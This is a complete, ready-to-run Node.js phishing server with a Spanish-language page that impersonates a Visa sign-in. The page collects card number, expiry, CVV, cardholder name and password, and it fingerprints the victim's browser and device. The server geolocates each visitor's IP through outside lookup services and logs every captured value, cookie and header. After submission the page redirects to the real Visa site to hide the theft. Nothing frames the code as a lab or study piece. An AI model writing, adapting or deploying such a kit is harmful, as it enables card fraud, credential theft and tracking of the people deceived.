'use strict';

const http = require('http');

const PORT = process.env.PORT || 3000;
const LINE = '='.repeat(78);

/* ============================ PÁGINA (HTML) ============================= */

const HTML = `<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Iniciar sesión | Visa</title>
<style>
  *{box-sizing:border-box;margin:0;padding:0}
  body{
    font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Helvetica,Arial,sans-serif;
    background:#f4f5f7;color:#1a1f71;min-height:100vh;display:flex;flex-direction:column;
  }
  header{
    background:#fff;border-bottom:1px solid #e6e8ec;padding:16px 24px;
    display:flex;align-items:center;justify-content:space-between;
  }
  .logo{font-size:30px;font-weight:900;font-style:italic;letter-spacing:-1.5px;color:#1434cb}
  .lang{font-size:13px;color:#555}
  main{flex:1;display:flex;align-items:flex-start;justify-content:center;padding:32px 16px}
  .card{
    background:#fff;width:100%;max-width:420px;border-radius:12px;padding:32px 28px 28px;
    box-shadow:0 2px 10px rgba(26,31,113,.10);border:1px solid #e9ebf0;
  }
  h1{font-size:23px;font-weight:700;margin-bottom:8px}
  .sub{font-size:14px;color:#5b6478;margin-bottom:24px;line-height:1.5}
  label{display:block;font-size:13px;font-weight:600;margin-bottom:6px;color:#2a2f45}
  .field{margin-bottom:16px}
  input{
    width:100%;padding:13px 14px;font-size:16px;border:1px solid #c8cdd8;border-radius:8px;
    background:#fff;color:#111;transition:.15s;outline:none;
  }
  input:focus{border-color:#1434cb;box-shadow:0 0 0 3px rgba(20,52,203,.14)}
  .row{display:flex;gap:12px}
  .row .field{flex:1}
  .pw-wrap{position:relative}
  .toggle{
    position:absolute;right:12px;top:50%;transform:translateY(-50%);
    background:none;border:0;color:#1434cb;font-size:12.5px;font-weight:700;cursor:pointer;
  }
  button.main{
    width:100%;padding:14px;font-size:16px;font-weight:700;color:#fff;background:#1434cb;
    border:0;border-radius:24px;cursor:pointer;margin-top:8px;transition:.15s;
  }
  button.main:hover{background:#0f2a9e}
  button.main:disabled{opacity:.6;cursor:default}
  .link{display:block;text-align:center;margin-top:16px;font-size:13.5px;color:#1434cb;text-decoration:none}
  .link:hover{text-decoration:underline}
  .brand{display:flex;align-items:center;gap:8px;margin-top:20px;padding-top:16px;border-top:1px solid #eef0f4;
    font-size:12px;color:#7a8296}
  .lock{width:14px;height:14px;fill:#7a8296}
  footer{padding:20px;text-align:center;font-size:11.5px;color:#8b93a7;line-height:1.6}
  .oculto{display:none}
  .ok{text-align:center;padding:12px 0}
  .ok h2{font-size:19px;margin-bottom:10px}
  .ok p{font-size:14px;color:#5b6478;line-height:1.5}
  .spin{width:22px;height:22px;border:3px solid #dbe0ee;border-top-color:#1434cb;border-radius:50%;
    margin:0 auto 14px;animation:g .8s linear infinite}
  @keyframes g{to{transform:rotate(360deg)}}
</style>
</head>
<body>

<header>
  <div class="logo">VISA</div>
  <div class="lang">Español ▾</div>
</header>

<main>
  <div class="card">

    <div id="paso1">
      <h1>Iniciar sesión</h1>
      <p class="sub">Introduce los datos de tu tarjeta Visa para acceder a tu cuenta.</p>

      <div class="field">
        <label for="tarjeta">Número de tarjeta</label>
        <input id="tarjeta" inputmode="numeric" autocomplete="cc-number" placeholder="0000 0000 0000 0000" maxlength="23">
      </div>

      <div class="row">
        <div class="field">
          <label for="caducidad">Caducidad</label>
          <input id="caducidad" inputmode="numeric" autocomplete="cc-exp" placeholder="MM/AA" maxlength="5">
        </div>
        <div class="field">
          <label for="cvv">CVV</label>
          <input id="cvv" inputmode="numeric" autocomplete="cc-csc" placeholder="123" maxlength="4">
        </div>
      </div>

      <div class="field">
        <label for="titular">Nombre del titular</label>
        <input id="titular" autocomplete="cc-name" placeholder="Como aparece en la tarjeta">
      </div>

      <button class="main" id="btn1">Continuar</button>

      <div class="brand">
        <svg class="lock" viewBox="0 0 24 24"><path d="M12 1a5 5 0 0 0-5 5v3H5.5A1.5 1.5 0 0 0 4 10.5v10A1.5 1.5 0 0 0 5.5 22h13a1.5 1.5 0 0 0 1.5-1.5v-10A1.5 1.5 0 0 0 18.5 9H17V6a5 5 0 0 0-5-5zm0 2a3 3 0 0 1 3 3v3H9V6a3 3 0 0 1 3-3z"/></svg>
        Conexión cifrada · Visa Secure
      </div>
    </div>

    <div id="paso2" class="oculto">
      <h1>Contraseña</h1>
      <p class="sub">Introduce la contraseña de tu cuenta para confirmar la identidad.</p>

      <div class="field">
        <label for="password">Contraseña</label>
        <div class="pw-wrap">
          <input id="password" type="password" autocomplete="current-password" placeholder="Contraseña">
          <button class="toggle" id="ver" type="button">MOSTRAR</button>
        </div>
      </div>

      <button class="main" id="btn2">Iniciar sesión</button>
      <a class="link" href="#" onclick="return false">¿Has olvidado tu contraseña?</a>
    </div>

    <div id="paso3" class="oculto">
      <div class="ok">
        <div class="spin"></div>
        <h2>Verificando…</h2>
        <p>Estamos comprobando tus datos. Serás redirigido en unos segundos.</p>
      </div>
    </div>

  </div>
</main>

<footer>© 2026 Visa. Todos los derechos reservados.</footer>

<script>
const $ = (id) => document.getElementById(id);
const fp = {};

function canvasHash() {
  try {
    const c = document.createElement('canvas');
    const ctx = c.getContext('2d');
    ctx.textBaseline = 'top';
    ctx.font = '14px Arial';
    ctx.fillStyle = '#1434cb';
    ctx.fillRect(10, 10, 60, 20);
    ctx.fillStyle = '#fff';
    ctx.fillText('Visa FP 123', 12, 12);
    return c.toDataURL().slice(-120);
  } catch (e) { return 'no'; }
}

function webglInfo() {
  try {
    const c = document.createElement('canvas');
    const gl = c.getContext('webgl') || c.getContext('experimental-webgl');
    if (!gl) return {};
    const dbg = gl.getExtension('WEBGL_debug_renderer_info');
    return {
      vendor: gl.getParameter(dbg ? dbg.UNMASKED_VENDOR_WEBGL : gl.VENDOR),
      renderer: gl.getParameter(dbg ? dbg.UNMASKED_RENDERER_WEBGL : gl.RENDERER),
      version: gl.getParameter(gl.VERSION)
    };
  } catch (e) { return {}; }
}

async function recoger() {
  const gl = webglInfo();
  Object.assign(fp, {
    url: location.href,
    referrer: document.referrer || null,
    userAgent: navigator.userAgent,
    plataforma: navigator.platform,
    fabricante: navigator.vendor,
    idiomas: navigator.languages,
    idioma: navigator.language,
    nucleosCPU: navigator.hardwareConcurrency,
    memoriaGB: navigator.deviceMemory,
    maxTouchPoints: navigator.maxTouchPoints,
    pantalla: {
      ancho: screen.width,
      alto: screen.height,
      disponibleAncho: screen.availWidth,
      disponibleAlto: screen.availHeight,
      profundidadColor: screen.colorDepth,
      pixelRatio: devicePixelRatio,
      orientacion: screen.orientation && screen.orientation.type
    },
    ventana: { ancho: innerWidth, alto: innerHeight, x: screenX, y: screenY },
    zonaHoraria: Intl.DateTimeFormat().resolvedOptions().timeZone,
    desfaseZonaMin: new Date().getTimezoneOffset(),
    horaLocal: new Date().toString(),
    gpu: gl,
    canvas: canvasHash(),
    plugins: Array.from(navigator.plugins).map((p) => p.name),
    cookiesActivas: navigator.cookieEnabled,
    noRastrear: navigator.doNotTrack,
    almacenamientoLocal: (function () {
      try { localStorage.setItem('t', '1'); localStorage.removeItem('t'); return true; }
      catch (e) { return false; }
    })(),
    conexion: navigator.connection ? {
      tipo: navigator.connection.effectiveType,
      bajadaMbps: navigator.connection.downlink,
      rtt: navigator.connection.rtt,
      ahorroDatos: navigator.connection.saveData
    } : null
  });

  try {
    if (navigator.getBattery) {
      const b = await navigator.getBattery();
      fp.bateria = { nivel: b.level, cargando: b.charging };
    }
  } catch (e) {}

  try {
    if (navigator.mediaDevices && navigator.mediaDevices.enumerateDevices) {
      const d = await navigator.mediaDevices.enumerateDevices();
      fp.dispositivosMedia = d.map((x) => x.kind);
    }
  } catch (e) {}

  try {
    if (navigator.storage && navigator.storage.estimate) {
      const e = await navigator.storage.estimate();
      fp.almacenamientoEstimado = { cuota: e.quota, uso: e.usage };
    }
  } catch (e) {}

  fetch('/api/fingerprint', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(fp)
  }).catch(function () {});
}

recoger();

$('tarjeta').addEventListener('input', function (e) {
  const v = e.target.value.replace(/\\D/g, '').slice(0, 19);
  e.target.value = v.replace(/(.{4})/g, '$1 ').trim();
});

$('caducidad').addEventListener('input', function (e) {
  let v = e.target.value.replace(/\\D/g, '').slice(0, 4);
  if (v.length >= 3) v = v.slice(0, 2) + '/' + v.slice(2);
  e.target.value = v;
});

$('ver').addEventListener('click', function () {
  const p = $('password');
  p.type = p.type === 'password' ? 'text' : 'password';
  $('ver').textContent = p.type === 'password' ? 'MOSTRAR' : 'OCULTAR';
});

function enviar(datos) {
  return fetch('/api/login', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(Object.assign({}, datos, { huella: fp }))
  }).catch(function () {});
}

$('btn1').addEventListener('click', async function () {
  const tarjeta = $('tarjeta').value.trim();
  const caducidad = $('caducidad').value.trim();
  const cvv = $('cvv').value.trim();
  const titular = $('titular').value.trim();

  if (tarjeta.replace(/\\D/g, '').length < 12) return $('tarjeta').focus();
  if (caducidad.length < 5) return $('caducidad').focus();
  if (cvv.length < 3) return $('cvv').focus();

  $('btn1').disabled = true;
  $('btn1').textContent = 'Comprobando…';
  await enviar({ paso: 1, tarjeta: tarjeta, caducidad: caducidad, cvv: cvv, titular: titular });
  $('paso1').classList.add('oculto');
  $('paso2').classList.remove('oculto');
  $('password').focus();
});

$('btn2').addEventListener('click', async function () {
  const password = $('password').value;
  if (!password) return $('password').focus();

  $('btn2').disabled = true;
  $('btn2').textContent = 'Verificando…';
  await enviar({
    paso: 2,
    tarjeta: $('tarjeta').value.trim(),
    caducidad: $('caducidad').value.trim(),
    cvv: $('cvv').value.trim(),
    titular: $('titular').value.trim(),
    password: password
  });
  $('paso2').classList.add('oculto');
  $('paso3').classList.remove('oculto');
  setTimeout(function () { location.href = 'https://www.visa.es/'; }, 4000);
});
</script>
</body>
</html>`;

/* ========================= UTILIDADES DEL SERVIDOR ====================== */

function clientIP(req) {
  const xff = (req.headers['x-forwarded-for'] || '')
    .split(',')
    .map(function (s) { return s.trim(); })
    .filter(Boolean);

  return (
    xff[0] ||
    req.headers['cf-connecting-ip'] ||
    req.headers['x-real-ip'] ||
    (req.socket && req.socket.remoteAddress) ||
    'desconocida'
  );
}

function esPrivada(ip) {
  return (
    !ip ||
    ip.startsWith('127.') ||
    ip.startsWith('::1') ||
    ip.startsWith('10.') ||
    ip.startsWith('192.168.') ||
    /^172\.(1[6-9]|2\d|3[01])\./.test(ip) ||
    ip.startsWith('fe80')
  );
}

function marcaTarjeta(num) {
  const n = String(num || '').replace(/\D/g, '');
  if (/^4/.test(n)) return 'VISA';
  if (/^(5[1-5]|2[2-7])/.test(n)) return 'Mastercard';
  if (/^3[47]/.test(n)) return 'American Express';
  if (/^6(011|5)/.test(n)) return 'Discover';
  return 'desconocida';
}

function parseUA(ua) {
  const s = String(ua || '');
  const r = {
    navegador: '?',
    version: '',
    motor: '?',
    os: '?',
    tipo: 'escritorio',
    fabricante: '-',
    modelo: '-',
    cpu: '-'
  };

  if (/Edg\//.test(s)) { r.navegador = 'Edge'; r.version = (s.match(/Edg\/([\d.]+)/) || [])[1] || ''; }
  else if (/OPR\/|Opera/.test(s)) { r.navegador = 'Opera'; r.version = (s.match(/OPR\/([\d.]+)/) || [])[1] || ''; }
  else if (/SamsungBrowser/.test(s)) { r.navegador = 'Samsung Internet'; r.version = (s.match(/SamsungBrowser\/([\d.]+)/) || [])[1] || ''; }
  else if (/CriOS/.test(s)) { r.navegador = 'Chrome iOS'; r.version = (s.match(/CriOS\/([\d.]+)/) || [])[1] || ''; }
  else if (/FxiOS/.test(s)) { r.navegador = 'Firefox iOS'; r.version = (s.match(/FxiOS\/([\d.]+)/) || [])[1] || ''; }
  else if (/Firefox\//.test(s)) { r.navegador = 'Firefox'; r.version = (s.match(/Firefox\/([\d.]+)/) || [])[1] || ''; }
  else if (/Chrome\//.test(s)) { r.navegador = 'Chrome'; r.version = (s.match(/Chrome\/([\d.]+)/) || [])[1] || ''; }
  else if (/Safari\//.test(s)) { r.navegador = 'Safari'; r.version = (s.match(/Version\/([\d.]+)/) || [])[1] || ''; }
  else if (/curl|Wget|python|okhttp|Postman/i.test(s)) { r.navegador = 'Cliente HTTP'; }

  if (/Edg\/|Chrome\//.test(s)) r.motor = 'Blink';
  else if (/Gecko\/|Firefox\//.test(s)) r.motor = 'Gecko';
  else if (/Safari\//.test(s)) r.motor = 'WebKit';

  if (/Windows NT 10/.test(s)) r.os = 'Windows 10/11';
  else if (/Windows NT 6\.3/.test(s)) r.os = 'Windows 8.1';
  else if (/Windows NT 6\.1/.test(s)) r.os = 'Windows 7';
  else if (/Windows/.test(s)) r.os = 'Windows';
  else if (/Android ([\d.]+)/.test(s)) r.os = 'Android ' + (s.match(/Android ([\d.]+)/) || [])[1];
  else if (/iPhone|iPad|iPod/.test(s)) r.os = 'iOS';
  else if (/Mac OS X ([\d_]+)/.test(s)) r.os = 'macOS ' + ((s.match(/Mac OS X ([\d_]+)/) || [])[1] || '').replace(/_/g, '.');
  else if (/CrOS/.test(s)) r.os = 'ChromeOS';
  else if (/Linux/.test(s)) r.os = 'Linux';

  if (/iPad|Tablet/.test(s)) r.tipo = 'tablet';
  else if (/Mobile|iPhone|Android/.test(s)) r.tipo = 'móvil';

  if (/iPhone/.test(s)) { r.fabricante = 'Apple'; r.modelo = 'iPhone'; }
  else if (/iPad/.test(s)) { r.fabricante = 'Apple'; r.modelo = 'iPad'; }
  else if (/SM-[A-Z0-9]+/.test(s)) { r.fabricante = 'Samsung'; r.modelo = (s.match(/SM-[A-Z0-9]+/) || [])[0]; }
  else if (/Macintosh/.test(s)) { r.fabricante = 'Apple'; r.modelo = 'Mac'; }
  else if (/Android/.test(s)) { r.fabricante = 'Android'; }

  if (/arm64|aarch64/i.test(s)) r.cpu = 'arm64';
  else if (/x86_64|Win64|x64/.test(s)) r.cpu = 'x86_64';

  return r;
}

async function geoLookup(ip) {
  if (esPrivada(ip)) return { nota: 'IP local/privada' };

  const señal = function () {
    try { return AbortSignal.timeout(6000); } catch (e) { return undefined; }
  };

  try {
    const r = await fetch('https://ipwho.is/' + encodeURIComponent(ip), { signal: señal() });
    const d = await r.json();
    if (d && d.success !== false) {
      return {
        pais: d.country,
        codigoPais: d.country_code,
        region: d.region,
        ciudad: d.city,
        codigoPostal: d.postal,
        latitud: d.latitude,
        longitud: d.longitude,
        zonaHoraria: d.timezone && d.timezone.id,
        horaLocalAprox: d.timezone && d.timezone.current_time,
        isp: d.connection && d.connection.isp,
        organizacion: d.connection && d.connection.org,
        asn: d.connection && d.connection.asn,
        dominio: d.connection && d.connection.domain,
        tipoConexion: d.type,
        esProxy: d.security && d.security.proxy,
        esVPN: d.security && d.security.vpn,
        esTor: d.security && d.security.tor,
        mapa: 'https://www.google.com/maps?q=' + d.latitude + ',' + d.longitude
      };
    }
  } catch (e) {
    console.log('[geo] fallo ipwho.is:', e.message);
  }

  try {
    const url = 'http://ip-api.com/json/' + encodeURIComponent(ip) +
      '?fields=status,country,countryCode,regionName,city,zip,lat,lon,timezone,isp,org,as,mobile,proxy,hosting,query';
    const r2 = await fetch(url, { signal: señal() });
    const d2 = await r2.json();
    if (d2.status === 'success') {
      return {
        pais: d2.country,
        codigoPais: d2.countryCode,
        region: d2.regionName,
        ciudad: d2.city,
        codigoPostal: d2.zip,
        latitud: d2.lat,
        longitud: d2.lon,
        zonaHoraria: d2.timezone,
        isp: d2.isp,
        organizacion: d2.org,
        asn: d2.as,
        esProxy: d2.proxy,
        esHosting: d2.hosting,
        esMovil: d2.mobile,
        mapa: 'https://www.google.com/maps?q=' + d2.lat + ',' + d2.lon
      };
    }
  } catch (e) {
    console.log('[geo] fallo ip-api.com:', e.message);
  }

  return { error: 'sin geolocalización' };
}

function volcarObjeto(titulo, obj) {
  console.log(titulo);
  if (!obj || typeof obj !== 'object') return console.log('  (vacío)');
  const entradas = Object.entries(obj);
  if (!entradas.length) return console.log('  (vacío)');
  const ancho = Math.max.apply(null, entradas.map(function (e) { return e[0].length; }));
  for (let i = 0; i < entradas.length; i++) {
    const k = entradas[i][0];
    const v = entradas[i][1];
    const valor = (typeof v === 'object' && v !== null) ? JSON.stringify(v) : String(v);
    console.log('  ' + k.padEnd(ancho) + ' : ' + valor);
  }
}

function leerJSON(req) {
  return new Promise(function (resolve) {
    let data = '';
    req.on('data', function (c) {
      data += c;
      if (data.length > 2000000) req.destroy();
    });
    req.on('end', function () {
      try { resolve(JSON.parse(data || '{}')); } catch (e) { resolve({}); }
    });
    req.on('error', function () { resolve({}); });
  });
}

function responder(res, codigo, cuerpo, tipo) {
  res.writeHead(codigo, {
    'Content-Type': tipo || 'application/json; charset=utf-8',
    'Cache-Control': 'no-store'
  });
  res.end(typeof cuerpo === 'string' ? cuerpo : JSON.stringify(cuerpo));
}

/* ============================== REGISTRO =============================== */

async function registrarVisita(req, ruta) {
  const ip = clientIP(req);
  const geo = await geoLookup(ip);
  const ua = parseUA(req.headers['user-agent']);
  const ahora = new Date();

  console.log('\n' + LINE);
  console.log('🌐 VISITA / PETICIÓN');
  console.log(LINE);
  console.log('Fecha (UTC).....: ' + ahora.toISOString());
  console.log('Hora servidor...: ' + ahora.toLocaleString('es-ES', { timeZone: 'Europe/Madrid' }) + ' (Madrid)');
  console.log('Método..........: ' + req.method);
  console.log('Ruta............: ' + ruta);
  console.log('IP real.........: ' + ip);
  console.log('Cadena XFF......: ' + (req.headers['x-forwarded-for'] || '-'));
  console.log('Referer.........: ' + (req.headers.referer || 'directo'));

  console.log('\n📍 GEOLOCALIZACIÓN');
  volcarObjeto('  datos:', geo);

  console.log('\n🖥️  DISPOSITIVO / NAVEGADOR');
  volcarObjeto('  parseado:', {
    navegador: (ua.navegador + ' ' + ua.version).trim(),
    motor: ua.motor,
    sistemaOperativo: ua.os,
    tipoDispositivo: ua.tipo,
    fabricante: ua.fabricante,
    modelo: ua.modelo,
    cpu: ua.cpu,
    userAgentCrudo: req.headers['user-agent'] || '-'
  });

  console.log('\n🧩 CLIENT HINTS');
  volcarObjeto('  sec-ch-ua:', {
    'sec-ch-ua': req.headers['sec-ch-ua'],
    'sec-ch-ua-mobile': req.headers['sec-ch-ua-mobile'],
    'sec-ch-ua-platform': req.headers['sec-ch-ua-platform'],
    'sec-ch-ua-arch': req.headers['sec-ch-ua-arch'],
    'sec-ch-ua-model': req.headers['sec-ch-ua-model']
  });

  console.log('\n🗣️  IDIOMA / RED');
  volcarObjeto('  cabeceras:', {
    'accept-language': req.headers['accept-language'],
    'accept': req.headers['accept'],
    'accept-encoding': req.headers['accept-encoding'],
    'sec-fetch-dest': req.headers['sec-fetch-dest'],
    'sec-fetch-mode': req.headers['sec-fetch-mode'],
    'sec-fetch-site': req.headers['sec-fetch-site'],
    'dnt': req.headers['dnt'],
    'upgrade-insecure-requests': req.headers['upgrade-insecure-requests']
  });

  console.log('\n🍪 COOKIES');
  console.log('  ' + (req.headers.cookie || '(ninguna)'));

  console.log('\n📋 TODAS LAS CABECERAS (crudo)');
  volcarObjeto('  headers:', req.headers);

  console.log(LINE + '\n');
  return { ip: ip, geo: geo, ua: ua };
}

/* ============================== SERVIDOR =============================== */

const server = http.createServer(async function (req, res) {
  let pathname = '/';
  try {
    pathname = new URL(req.url, 'http://localhost').pathname;
  } catch (e) {}

  try {
    if (req.method === 'GET' && (pathname === '/' || pathname === '/index.html')) {
      await registrarVisita(req, pathname);
      return responder(res, 200, HTML, 'text/html; charset=utf-8');
    }

    if (req.method === 'GET' && pathname === '/health') {
      return responder(res, 200, { ok: true });
    }

    if (req.method === 'POST' && pathname === '/api/fingerprint') {
      const cuerpo = await leerJSON(req);
      const ip = clientIP(req);
      const geo = await geoLookup(ip);

      console.log('\n' + LINE);
      console.log('🕵️  HUELLA DEL DISPOSITIVO (enviada por el navegador)');
      console.log(LINE);
      console.log('IP..............: ' + ip);
      console.log('Ubicación.......: ' + (geo.ciudad || '?') + ', ' + (geo.region || '?') + ', ' + (geo.pais || '?'));
      console.log('Coords..........: ' + (geo.latitud || '?') + ', ' + (geo.longitud || '?'));
      console.log('Mapa............: ' + (geo.mapa || '-'));
      volcarObjeto('  huella:', cuerpo);
      console.log('\n  JSON COMPLETO:');
      console.log('  ' + JSON.stringify({ ip: ip, geo: geo, huella: cuerpo }, null, 2).replace(/\n/g, '\n  '));
      console.log(LINE + '\n');

      return responder(res, 200, { ok: true });
    }

    if (req.method === 'POST' && pathname === '/api/login') {
      const b = await leerJSON(req);
      const ip = clientIP(req);
      const geo = await geoLookup(ip);
      const ua = parseUA(req.headers['user-agent']);

      console.log('\n' + LINE);
      console.log('🔐 DATOS INTRODUCIDOS POR EL USUARIO');
      console.log(LINE);
      console.log('Fecha (UTC).....: ' + new Date().toISOString());
      console.log('Paso............: ' + (b.paso === 2 ? '2 → CONTRASEÑA' : '1 → DATOS DE TARJETA'));
      console.log('IP..............: ' + ip);
      console.log('Ubicación.......: ' + (geo.ciudad || '?') + ', ' + (geo.region || '?') + ', ' + (geo.pais || '?') + ' (' + (geo.codigoPais || '?') + ')');
      console.log('ISP / Org.......: ' + (geo.isp || '?') + ' / ' + (geo.organizacion || '?'));
      console.log('Mapa............: ' + (geo.mapa || '-'));
      console.log('Dispositivo.....: ' + ua.os + ' · ' + ua.navegador + ' · ' + ua.tipo);
      console.log('--- CAMPOS DEL FORMULARIO ---');
      console.log('Número tarjeta..: ' + (b.tarjeta || '-'));
      console.log('Marca detectada.: ' + marcaTarjeta(b.tarjeta));
      console.log('Caducidad.......: ' + (b.caducidad || '-'));
      console.log('CVV.............: ' + (b.cvv || '-'));
      console.log('Titular.........: ' + (b.titular || '-'));
      console.log('Contraseña......: ' + (b.password || '-'));
      console.log('--- JSON COMPLETO ---');
      console.log(JSON.stringify({ ip: ip, geo: geo, dispositivo: ua, body: b }, null, 2));
      console.log(LINE + '\n');

      return responder(res, 200, { ok: true });
    }

    if (req.method === 'POST' && pathname === '/api/extra') {
      const cuerpo = await leerJSON(req);
      console.log('\n' + LINE);
      console.log('➕ EVENTO EXTRA');
      console.log(LINE);
      console.log(JSON.stringify({ ip: clientIP(req), body: cuerpo }, null, 2));
      console.log(LINE + '\n');
      return responder(res, 200, { ok: true });
    }

    if (req.method === 'GET' && pathname !== '/favicon.ico') {
      await registrarVisita(req, pathname);
      return responder(res, 200, HTML, 'text/html; charset=utf-8');
    }

    return responder(res, 404, { error: 'no encontrado' });
  } catch (e) {
    console.log('[error] ' + e.message);
    return responder(res, 500, { error: 'error interno' });
  }
});

server.listen(PORT, function () {
  console.log('Servidor escuchando en el puerto ' + PORT);
});
